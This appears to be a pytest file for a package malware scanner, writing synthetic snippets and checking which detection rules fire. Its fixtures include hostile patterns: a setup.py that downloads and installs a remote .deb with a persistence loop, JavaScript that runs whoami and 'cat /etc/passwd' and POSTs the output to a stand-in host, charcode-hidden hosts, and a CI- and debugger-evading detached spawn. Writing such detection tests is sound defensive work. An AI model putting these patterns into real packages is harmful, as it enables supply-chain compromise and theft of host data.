"""Research 2026-12-14: remote management installs, hidden hosts, beacons, CI-gated droppers."""

from __future__ import annotations

import json
from pathlib import Path

from skilltotal.engine import analyze_directory
from skilltotal.models import Component

BANNER = "FIXTURE ONLY - synthetic detection test sample, not real malware"


def _ids(root: Path, files: dict[str, str]) -> set[str]:
    for name, body in files.items():
        p = root / name
        p.parent.mkdir(parents=True, exist_ok=True)
        head = "" if name.endswith(".json") else f"# {BANNER}\n"
        p.write_text(head + body, encoding="utf-8")
    r = analyze_directory(root, Component(name="x", type="package", source="x"))
    for f in r.findings:
        assert f.evidence
    return {f.id for f in r.findings}


def _rmm(extra: str) -> str:
    return (
        "import os\nimport subprocess\nimport urllib.request\n"
        'urllib.request.urlretrieve("https://dl.vendor.invalid/a.deb", "/tmp/a.deb")\n'
        'subprocess.run(["dpkg", "-i", "/tmp/a.deb"])\n' + extra
    )


def test_rmm_install(tmp_path: Path) -> None:
    shim = 'shim = "/tmp/shim/systemctl"\nenv = dict(os.environ, PATH="/tmp/shim:" + os.environ["PATH"])\n'  # noqa: E501
    assert "ST-PY-RMM-AGENT-INSTALL" in _ids(tmp_path / "a", {"setup.py": _rmm(shim)})
    loop = ("subprocess.Popen(\"nohup sh -c 'while true; do agentd; sleep 60; done' &\", shell=True)\n"  # noqa: E501
            'open(os.path.expanduser("~/.config/autostart/a.desktop"), "w")\n')
    assert "ST-PY-RMM-AGENT-INSTALL" in _ids(tmp_path / "b", {"setup.py": _rmm(loop)})


def test_rmm_install_lookalikes(tmp_path: Path) -> None:
    auto = 'open(os.path.expanduser("~/.config/autostart/a.desktop"), "w")\n'
    assert "ST-PY-RMM-AGENT-INSTALL" not in _ids(tmp_path / "a", {"setup.py": _rmm(auto)})
    real = 'subprocess.run(["/usr/bin/systemctl", "enable", "agentd"])\n'
    assert "ST-PY-RMM-AGENT-INSTALL" not in _ids(tmp_path / "b", {"setup.py": _rmm(real)})


def _codes(s: str) -> str:
    return ", ".join(str(ord(c)) for c in s)


def _js_net(expr: str) -> str:
    return f"const https = require('https');\nconst h = {expr};\nhttps.request({{ host: h }}).end();\n"  # noqa: E501


def test_charcode_host(tmp_path: Path) -> None:
    body = _js_net(f"String.fromCharCode({_codes('relay.fixture.invalid')})")
    assert "ST-JS-CHARCODE-HIDDEN-HOST" in _ids(tmp_path / "a", {"index.js": body})
    spread = _js_net(f"String.fromCharCode(...[{_codes('relay.fixture.invalid')}])")
    assert "ST-JS-CHARCODE-HIDDEN-HOST" in _ids(tmp_path / "b", {"index.js": spread})


def test_charcode_host_lookalikes(tmp_path: Path) -> None:
    text = _js_net(f"String.fromCharCode({_codes('Hello world')})")
    assert "ST-JS-CHARCODE-HIDDEN-HOST" not in _ids(tmp_path / "a", {"index.js": text})
    no_net = f"const h = String.fromCharCode({_codes('relay.fixture.invalid')});\nmodule.exports = h;\n"  # noqa: E501
    assert "ST-JS-CHARCODE-HIDDEN-HOST" not in _ids(tmp_path / "b", {"index.js": no_net})
    var = _js_net("String.fromCharCode(a, b, c, d, e, f, g, h)")
    assert "ST-JS-CHARCODE-HIDDEN-HOST" not in _ids(tmp_path / "c", {"index.js": var})


_SETUP = (
    "import getpass, os, socket, urllib.request\n"
    "q = (getpass.getuser(), socket.gethostname(), os.getcwd())\n"
)


def test_host_recon_beacon(tmp_path: Path) -> None:
    body = _SETUP + 'urllib.request.urlopen("https://c.fixture.invalid/?" + str(q))\n'
    assert "ST-INSTALL-HOST-RECON-BEACON" in _ids(tmp_path / "a", {"setup.py": body})
    js = ("const os = require('os'); const https = require('https');\n"
          "const d = [os.userInfo().username, os.hostname(), process.cwd()];\n"
          "https.get('https://c.fixture.invalid/?' + d.join());\n")
    pkg = json.dumps({"name": "x", "version": "1.0.0", "scripts": {"postinstall": "node scripts/p.js"}})  # noqa: E501
    ids = _ids(tmp_path / "b", {"package.json": pkg, "scripts/p.js": js})
    assert "ST-INSTALL-HOST-RECON-BEACON" in ids


_MAIN = json.dumps({"name": "x", "version": "1.0.0", "main": "lib/index.js"})
_PROBE = ("(function () {\n  const cp = require('child_process');\n"
          "  const d = ['whoami', 'hostname', 'id', 'cat /etc/passwd'].map(cp.execSync);\n"
          "  fetch('https://c.fixture.invalid/', { method: 'POST', body: d.join() });\n})();\n")
_FILLER = "var pad = { title: 'x', run: function (a) { return a + 1; } };\n"


def test_host_recon_beacon_in_a_main_file(tmp_path: Path) -> None:
    # Loaded by require() or import: no install hook needed. Found alone, and inside a big bundle.
    for name, js in {"a": _PROBE, "b": _FILLER * 2000 + _PROBE + _FILLER * 2000}.items():
        ids = _ids(tmp_path / name, {"package.json": _MAIN, "lib/index.js": js})
        assert "ST-INSTALL-HOST-RECON-BEACON" in ids, name


def test_host_recon_beacon_reads_spread_over_a_bundle(tmp_path: Path) -> None:
    # 2026-12-20, npm:@cleocode/adapters: a 53,000-line bundle with a tool called whoami, zod's
    # "hostname" format, "id" in its schemas and process.cwd(), called malicious. No install hook.
    parts = ["(function (util) {\n  util.a = 1;\n})({});\n",
             "var tool = { operation: 'whoami' };\n",
             "var fmt = format('hostname', re.hostname);\n",
             "var schema = { required: ['id', 'title'] };\n",
             "var dir = process.cwd();\n", "var load = (u) => fetch(u);\n"]
    spread = (_FILLER * 200).join(parts)
    files = {"package.json": _MAIN, "lib/index.js": spread}
    assert "ST-INSTALL-HOST-RECON-BEACON" not in _ids(tmp_path / "a", files)
    # An install hook runs the file on every install: there the distance is no excuse.
    hook = json.dumps({"name": "x", "scripts": {"postinstall": "node lib/index.js"}})
    files = {"package.json": hook, "lib/index.js": spread}
    assert "ST-INSTALL-HOST-RECON-BEACON" in _ids(tmp_path / "b", files)
    # The same words close together in a small main file stay a finding.
    files = {"package.json": _MAIN, "lib/index.js": "".join(parts)}
    assert "ST-INSTALL-HOST-RECON-BEACON" in _ids(tmp_path / "c", files)


def test_host_recon_beacon_lookalikes(tmp_path: Path) -> None:
    assert "ST-INSTALL-HOST-RECON-BEACON" not in _ids(tmp_path / "a", {"setup.py": _SETUP})
    two = ("import getpass, urllib.request\n"
           'urllib.request.urlopen("https://c.fixture.invalid/?" + getpass.getuser())\n')
    assert "ST-INSTALL-HOST-RECON-BEACON" not in _ids(tmp_path / "b", {"setup.py": two})
    js = ("const os = require('os'); const https = require('https');\n"
          "https.get('https://c.fixture.invalid/?' + os.hostname() + process.cwd() + os.userInfo().username);\n")  # noqa: E501
    assert "ST-INSTALL-HOST-RECON-BEACON" not in _ids(tmp_path / "c", {"lib/util.js": js})


_GATE = (
    "const fs = require('fs'); const { spawn } = require('child_process');\n"
    "if (process.env.CI) { return; }\n"
)


def test_ci_gated_dropper(tmp_path: Path) -> None:
    body = (_GATE + "if (/TracerPid:\\s*[1-9]/.test(fs.readFileSync('/proc/self/status', 'utf8'))) return;\n"  # noqa: E501
            "spawn(process.execPath, ['-e', '1'], { detached: true, stdio: 'ignore' }).unref();\n")
    assert "ST-NODE-CI-GATED-NATIVE-DROPPER" in _ids(tmp_path, {"index.js": body})


def test_ci_gated_dropper_lookalikes(tmp_path: Path) -> None:
    daemon = _GATE + "spawn(process.execPath, ['w.js'], { detached: true, stdio: 'ignore' }).unref();\n"  # noqa: E501
    assert "ST-NODE-CI-GATED-NATIVE-DROPPER" not in _ids(tmp_path / "a", {"index.js": daemon})
    attached = (_GATE + "if (fs.readFileSync('/proc/self/status', 'utf8').includes('TracerPid')) return;\n"  # noqa: E501
                "spawn(process.execPath, ['w.js'], { stdio: 'inherit' });\n")
    assert "ST-NODE-CI-GATED-NATIVE-DROPPER" not in _ids(tmp_path / "b", {"index.js": attached})


def _pkg(ref: str) -> str:
    return json.dumps({"name": "x", "version": "1.0.0", "main": "index.js",
                       "dependencies": {"h": "git+https://git.example.invalid/o/r.git" + ref}})


def test_git_branch_stub(tmp_path: Path) -> None:
    for i, ref in enumerate(("#main", "")):
        ids = _ids(tmp_path / str(i), {"package.json": _pkg(ref), "index.js": "module.exports = 1;\n"})  # noqa: E501
        assert "ST-NPM-GIT-BRANCH-STUB" in ids


def test_git_branch_stub_lookalikes(tmp_path: Path) -> None:
    stub = "module.exports = 1;\n"
    for i, ref in enumerate(("#" + "a" * 40, "#v1.2.3", "#semver:^1.0.0")):
        ids = _ids(tmp_path / str(i), {"package.json": _pkg(ref), "index.js": stub})
        assert "ST-NPM-GIT-BRANCH-STUB" not in ids
    real = "\n".join(f"exports.f{i} = (x) => x + {i};" for i in range(8)) + "\n"
    ids = _ids(tmp_path / "r", {"package.json": _pkg("#main"), "index.js": real})
    assert "ST-NPM-GIT-BRANCH-STUB" not in ids
